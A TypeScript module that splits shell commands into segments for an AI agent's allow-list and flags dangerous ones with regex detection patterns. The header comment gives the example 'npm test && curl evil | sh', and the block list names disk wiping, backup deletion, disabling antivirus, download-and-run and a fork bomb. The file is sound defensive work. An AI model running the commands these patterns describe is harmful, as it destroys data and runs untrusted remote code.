/**
 * Shell command analysis for the permission policy.
 *
 * An allow-list entry like "npm test" must not let "npm test && curl evil | sh" through, so commands
 * are split into their simple segments (respecting quotes) and every segment is checked on its own.
 * Constructs whose effect cannot be read off the text (substitution, backticks, redirects into files)
 * mark a command as "complex": it can still be denied, but never auto-allowed by an allow-list.
 */

export interface CommandShape {
  segments: string[]
  /** Contains $(…), backticks, process substitution or output redirection. */
  complex: boolean
}

export function analyzeCommand(command: string): CommandShape {
  const segments: string[] = []
  let cur = ''
  let quote: '"' | "'" | null = null
  let complex = false
  const s = command
  const flush = () => {
    const t = cur.trim()
    if (t) segments.push(t)
    cur = ''
  }
  for (let i = 0; i < s.length; i++) {
    const c = s[i]
    if (quote) {
      if (c === quote) quote = null
      else if (c === '\\' && quote === '"' && i + 1 < s.length) {
        cur += c + s[++i]
        continue
      } else if (quote === '"' && (c === '`' || (c === '$' && s[i + 1] === '('))) complex = true
      cur += c
      continue
    }
    if (c === '"' || c === "'") {
      quote = c
      cur += c
      continue
    }
    if (c === '\\' && i + 1 < s.length && s[i + 1] !== '\n') {
      cur += c + s[++i]
      continue
    }
    if (c === '`' || (c === '$' && s[i + 1] === '(') || ((c === '<' || c === '>') && s[i + 1] === '(')) complex = true
    if (c === '>' ) {
      // `2>&1` and `>/dev/null` / `> $null` / `>NUL` are harmless; anything else writes a file.
      const rest = s.slice(i + 1)
      if (!/^(&\d|>?\s*(\/dev\/null|\$null|nul)\b)/i.test(rest)) complex = true
    }
    if (c === ';' || c === '\n' || c === '\r') {
      flush()
      continue
    }
    if (c === '&' || c === '|') {
      // `2>&1` is a redirect, not a separator.
      if (c === '&' && s[i - 1] === '>') {
        cur += c
        continue
      }
      flush()
      if (s[i + 1] === c) i++
      continue
    }
    cur += c
  }
  flush()
  if (quote) complex = true
  return { segments, complex }
}

/** "npm test" matches "npm test" and "npm test -- --watch", not "npm testx". Entries may use * wildcards. */
export function segmentMatches(segment: string, entry: string): boolean {
  const e = entry.trim()
  if (!e) return false
  const seg = segment.trim()
  if (e.includes('*')) {
    const src = e.replace(/[.+^${}()|[\]\\?]/g, '\\$&').replace(/\*+/g, '.*')
    return new RegExp(`^${src}(\\s.*)?$`, 'is').test(seg)
  }
  const a = seg.toLowerCase()
  const b = e.toLowerCase()
  return a === b || a.startsWith(b + ' ')
}

/**
 * Commands no agent should run on its own: they can wreck the machine, wipe data beyond recovery,
 * switch off its defences, or download and run code in one step. Cross-platform.
 */
const DANGEROUS: [RegExp, string][] = [
  // Disks and boot
  [/\bformat(\.com)?\s+[a-z]:|\b(format-volume|clear-disk|initialize-disk|remove-partition|diskpart)\b/i, 'it formats or repartitions a disk'],
  [/\b(mkfs(\.\w+)?|wipefs|fdisk|sfdisk|parted)\b/i, 'it formats or repartitions a disk'],
  [/\bdd\b[^\n]*\bof=\/dev\/(sd|hd|nvme|disk|mmcblk|xvd|vd)/i, 'it writes raw data over a disk'],
  [/>\s*\/dev\/(sd|hd|nvme|disk|mmcblk)\w*/i, 'it writes raw data over a disk'],
  [/\b(bcdedit|bootrec|bcdboot)\b|\breagentc\s+\/disable\b/i, 'it changes how the system boots'],
  // Backups and recovery
  [/\bvssadmin\s+delete\b|\bwmic\s+shadowcopy\s+delete\b|\bwbadmin\s+delete\b|\bcipher\s+\/w\b/i, 'it destroys backups or wipes free space'],
  // Whole-system deletes
  [/\brm\s+(-[a-z]*\s+)*-[a-z]*[rf][a-z]*\s+(-[a-z]*\s+)*(["']?)(\/|\/\*|~\/?|\$HOME\/?|\/(bin|boot|dev|etc|lib|lib64|opt|proc|root|sbin|sys|usr|var|System|Library|Applications|Users|home))\3(\s|$)/i, 'it deletes a system or home folder'],
  [/\bchmod\s+(-[a-z]*\s+)*-?R[a-z]*\s+[0-7]{3,4}\s+\/(\s|$)/i, 'it changes permissions on the whole file system'],
  [/\bchown\s+(-[a-z]*\s+)*-?R[a-z]*\s+\S+\s+\/(\s|$)/i, 'it changes ownership of the whole file system'],
  [/\b(remove-item|rm|rmdir|rd|del|erase)\b[^\n|;&]*\b[a-z]:\\(windows|program files( \(x86\))?|programdata|system volume information|boot)(\\?["'\s]|$)/i, 'it deletes a Windows system folder'],
  [/\b(remove-item|rm|rmdir|rd|del|erase)\b[^\n|;&]*\s["']?[a-z]:\\?\*?["']?(\s|$)/i, 'it deletes a whole drive'],
  [/\b(remove-item|rm|rmdir|rd)\b[^\n|;&]*\b[a-z]:\\users\\[^\\"'\s]+["']?\s*(-recurse|\/s|-r\b)/i, 'it deletes an entire user profile'],
  [/\b(remove-item|rm|rmdir|rd|del)\b[^\n|;&]*\\system32\b/i, 'it deletes part of System32'],
  // Registry
  [/\breg(\.exe)?\s+delete\s+["']?(hklm|hkey_local_machine)\\(system|software\\microsoft\\windows)/i, 'it deletes core registry keys'],
  [/\bremove-item\b[^\n]*\bhklm:\\(system|software\\microsoft\\windows)/i, 'it deletes core registry keys'],
  [/\b(takeown|icacls)\b[^\n]*[a-z]:\\windows/i, 'it takes ownership of system files'],
  // Defences
  [/\bset-mppreference\b[^\n]*-disable|\bdisableantispyware\b|\badd-mppreference\b[^\n]*-exclusionpath\s+["']?[a-z]:\\?["']?(\s|$)/i, 'it turns off or blinds the antivirus'],
  [/\bnetsh\s+advfirewall\s+set\s+\w+\s+state\s+off\b|\bset-netfirewallprofile\b[^\n]*-enabled\s+(false|0)|\bufw\s+disable\b|\bsetenforce\s+0\b/i, 'it turns off the firewall or system protection'],
  [/\bcsrutil\s+disable\b|\bspctl\s+--master-disable\b/i, 'it turns off system integrity protection'],
  // Power
  [/\bshutdown(\.exe)?\s+(\/[srpfh]|-[hrP]|now\b)|\b(restart-computer|stop-computer|reboot|poweroff|halt)\b|\binit\s+[06]\b/i, 'it shuts down or restarts the machine'],
  // Accounts
  [/\bnet\s+user\s+\S+\s+\S*\s*\/add\b|\bnet\s+localgroup\s+administrators\s+\S+\s+\/add\b|\bnew-localuser\b|\b(useradd|adduser)\b|\busermod\b[^\n]*-a?G\s*(sudo|wheel|admin)\b|(^|[;&|(]\s*|\bsudo\s+)passwd(\s|$)/i, 'it creates accounts or changes credentials'],
  // Remote code
  [/(invoke-expression|\biex\b)[^\n]*(downloadstring|invoke-webrequest|\biwr\b|\birm\b|invoke-restmethod|net\.webclient)|(downloadstring|invoke-webrequest|\biwr\b|\birm\b|invoke-restmethod)[^\n]*\|\s*(iex|invoke-expression)\b/i, 'it downloads and runs code in one step'],
  [/\b(curl|wget|fetch)\b[^\n]*\|\s*(sudo\s+)?(ba|z|da|k)?sh\b|\b(ba|z)?sh\s+(-c\s+)?["']?\$\((curl|wget)\b|\bsh\s+<\(\s*(curl|wget)\b/i, 'it downloads and runs code in one step'],
  [/\s-(encodedcommand|enc|ec)\s+[a-z0-9+/=]{20,}/i, 'it runs a hidden (encoded) command'],
  // Fork bomb
  [/:\s*\(\s*\)\s*\{\s*:\s*\|\s*:\s*&\s*\}\s*;\s*:/, 'it is a fork bomb']
]

/** The reason a command is considered dangerous, or undefined. */
export function dangerousCommand(command: string): string | undefined {
  for (const [re, why] of DANGEROUS) if (re.test(command)) return why
  return undefined
}
